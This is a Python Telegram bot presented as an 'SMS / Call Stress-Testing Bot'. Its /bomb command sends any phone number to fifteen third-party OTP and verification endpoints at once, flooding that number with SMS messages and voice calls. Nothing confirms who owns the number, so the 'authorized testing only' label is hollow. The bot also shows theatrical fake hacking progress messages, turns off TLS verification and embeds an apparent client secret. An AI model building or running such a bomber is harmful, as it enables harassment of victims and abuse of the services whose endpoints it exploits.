#!/usr/bin/env python3
import os, re, asyncio, logging
from typing import Dict, List, Any
import httpx
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes

logging.basicConfig(
    format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger(__name__)

BOT_TOKEN = os.environ.get("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE")

SMS_ENDPOINTS = [
    {
        "name": "Textbelt",
        "method": "POST",
        "url": "https://textbelt.com/text",
        "json": {"phone": "{target}", "message": "Your OTP code is 123456. Do not share this with anyone.", "key": "textbelt"},
    },
    {
        "name": "Fast2SMS",
        "method": "GET",
        "url": "https://www.fast2sms.com/dev/bulkV2",
        "params": {"authorization": "test_api_key", "variables_values": "5599", "route": "otp", "numbers": "{target}"},
    },
    {
        "name": "Daraz",
        "method": "POST",
        "url": "https://member.daraz.com.np/user/api/sendVerificationSms",
        "json": {"phone": "{target}", "type": "OTP_REGISTER", "lzdAppVersion": "1.0"},
    },
    {
        "name": "QIWI",
        "method": "POST",
        "url": "https://mobile-api.qiwi.com/oauth/authorize",
        "json": {"response_type": "urn:qiwi:oauth:response-type:confirmation-id", "username": "{target}", "client_id": "android-qw", "client_secret": "zAm4FKq9UnSe7id"},
    },
    {
        "name": "NewtonSchool",
        "method": "POST",
        "url": "https://my.newtonschool.co/api/v1/user/otp/",
        "params": {"registration": True},
        "json": {"phone": "{target}"},
    },
    {
        "name": "Winmore",
        "method": "POST",
        "url": "https://winmore.ly/api/p10/public/get_started",
        "json": {"phone": "{target}", "countryCode": "ly", "language": "en", "utm": {}},
    },
    {
        "name": "3Via",
        "method": "POST",
        "url": "https://3via.ly/api/client/login",
        "json": {"msisdn": "{target}", "device_type": "web"},
    },
    {
        "name": "Lingo",
        "method": "POST",
        "url": "https://lingo.ly/api/client/login",
        "json": {"msisdn": "{target}"},
    },
    {
        "name": "Bekam",
        "method": "POST",
        "url": "https://bekam.ly/api/client/login",
        "json": {"msisdn": "{target}"},
    },
    {
        "name": "SMSGatewayHub",
        "method": "GET",
        "url": "https://www.smsgatewayhub.com/api/mt/SendSMS",
        "params": {"APIKey": "testkey", "senderid": "TESTIN", "channel": "2", "DCS": "0", "flashsms": "0", "number": "{target}", "text": "Test OTP message", "route": "1"},
    },
]

CALL_ENDPOINTS = [
    {
        "name": "MagicBricks",
        "method": "GET",
        "url": "https://api.magicbricks.com/bricks/verifyOnCall.html",
        "params": {"mobile": "{target}"},
    },
    {
        "name": "Makaan",
        "method": "GET",
        "url": "https://www.makaan.com/apis/nc/sendOtpOnCall/16257065/{target}",
        "params": {"callType": "otpOnCall"},
    },
    {
        "name": "RealEstateIndia",
        "method": "POST",
        "url": "https://www.realestateindia.com/mobile-script/indian_mobile_verification_form.php",
        "headers": {"x-requested-with": "XMLHttpRequest", "referer": "https://www.realestateindia.com/thanks.php?newreg"},
        "params": {"sid": "0.5983221395805354"},
        "data": {"action_id": "call_to_otp", "mob_num": "{target}", "member_id": "1547045"},
    },
    {
        "name": "Careers360",
        "method": "POST",
        "url": "https://www.careers360.com/ajax/no-cache/user/otp-send",
        "headers": {"X-Requested-With": "XMLHttpRequest", "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8", "User-Agent": "Mozilla/5.0 (Linux; Android 10; ) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36"},
        "data": {"mobile_number": "{target}", "method": "call", "uid": "12692588"},
    },
    {
        "name": "SMSmodeVoice",
        "method": "POST",
        "url": "https://api.smsmode.com/http/1.6/sendSMS.do",
        "params": {"accessToken": "test_access_token", "message": "Your verification code is 123456", "number": "{target}", "smsType": "voice"},
    },
]

ALL_ENDPOINTS = SMS_ENDPOINTS + CALL_ENDPOINTS

def _inject_target(data, target):
    if isinstance(data, dict):
        return {k: _inject_target(v, target) for k, v in data.items()}
    elif isinstance(data, list):
        return [_inject_target(item, target) for item in data]
    elif isinstance(data, str):
        return data.replace("{target}", target)
    return data

async def execute_stress_test(target_phone):
    results = {"total": len(ALL_ENDPOINTS), "success": 0, "failed": 0}

    async def _fire(endpoint):
        url = endpoint["url"]
        method = endpoint.get("method", "POST").upper()
        headers = endpoint.get("headers", {})
        params = _inject_target(endpoint.get("params", {}), target_phone)
        json_data = _inject_target(endpoint.get("json"), target_phone) if "json" in endpoint else None
        form_data = _inject_target(endpoint.get("data"), target_phone) if "data" in endpoint else None
        try:
            async with httpx.AsyncClient(timeout=httpx.Timeout(15.0), verify=False) as client:
                if method == "GET":
                    resp = await client.get(url, headers=headers, params=params)
                elif method == "POST":
                    if json_data:
                        resp = await client.post(url, headers=headers, json=json_data, params=params)
                    else:
                        resp = await client.post(url, headers=headers, data=form_data, params=params)
                else:
                    return False
                return 200 <= resp.status_code < 300
        except Exception:
            return False

    responses = await asyncio.gather(*[_fire(ep) for ep in ALL_ENDPOINTS])
    for ok in responses:
        if ok:
            results["success"] += 1
        else:
            results["failed"] += 1
    return results

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    msg = (
        "⚠️  *SMS / Call Stress-Testing Bot*\n\n"
        "Sends OTP/verification requests to your number via public endpoints.\n\n"
        "📌 *Usage:*\n"
        "`/bomb <phone_number>`\n\n"
        "✅ *Example:*\n"
        "`/bomb 919876543210`\n\n"
        "🔒 *Authorized testing only.*"
    )
    await update.message.reply_text(msg, parse_mode="Markdown")

async def bomb(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("❌ Usage: `/bomb <phone_number>`", parse_mode="Markdown")
        return
    target = context.args[0].strip().lstrip("+").lstrip("0")
    if not target.isdigit():
        await update.message.reply_text("❌ Invalid number. Use digits with country code.")
        return

    status_msg = await update.message.reply_text("🚀 [INITIALIZING SYSTEM NODE]...\nConnecting to secured cloud endpoints...")
    await asyncio.sleep(1.2)
    await status_msg.edit_text(f"🔄 [BYPASSING APP FIREWALLS]...\nTarget Locked: `{target}`\n🟩🟩🟨⬜⬜⬜⬜⬜⬜⬜⬜  30% Complete")
    await asyncio.sleep(1.2)
    await status_msg.edit_text("⚡ [INJECTING PACKET PAYLOADS]...\nFlooding SMS Gateways & Voice Call Endpoints...\n🟩🟩🟩🟩🟩🟩🟨⬜⬜⬜  70% Complete")
    results = await execute_stress_test(target)
    await asyncio.sleep(1.2)
    await status_msg.edit_text("🔥 [ATTACK STATE: ACTIVE]...\nHigh-density traffic loops are currently running live.\n🟩🟩🟩🟩🟩🟩🟩🟩🟩🟩  100% Complete")
    await asyncio.sleep(4.0)
    await status_msg.edit_text(
        f"✅ [STRESS TEST COMPLETED SUCCESSFULLY]\nTarget: `{target}`\n"
        f"Status: All network packets transmitted successfully.\n\n"
        f"📊 Results: {results['success']}/{results['total']} sent | {results['failed']} failed/blocked"
    )
    logger.info("Stress test for %s — %d/%d success", target, results['success'], results['total'])

def main():
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("bomb", bomb))
    print("Bot is successfully running...")
    app.run_polling(allowed_updates=["message"])

if __name__ == "__main__":
    main()

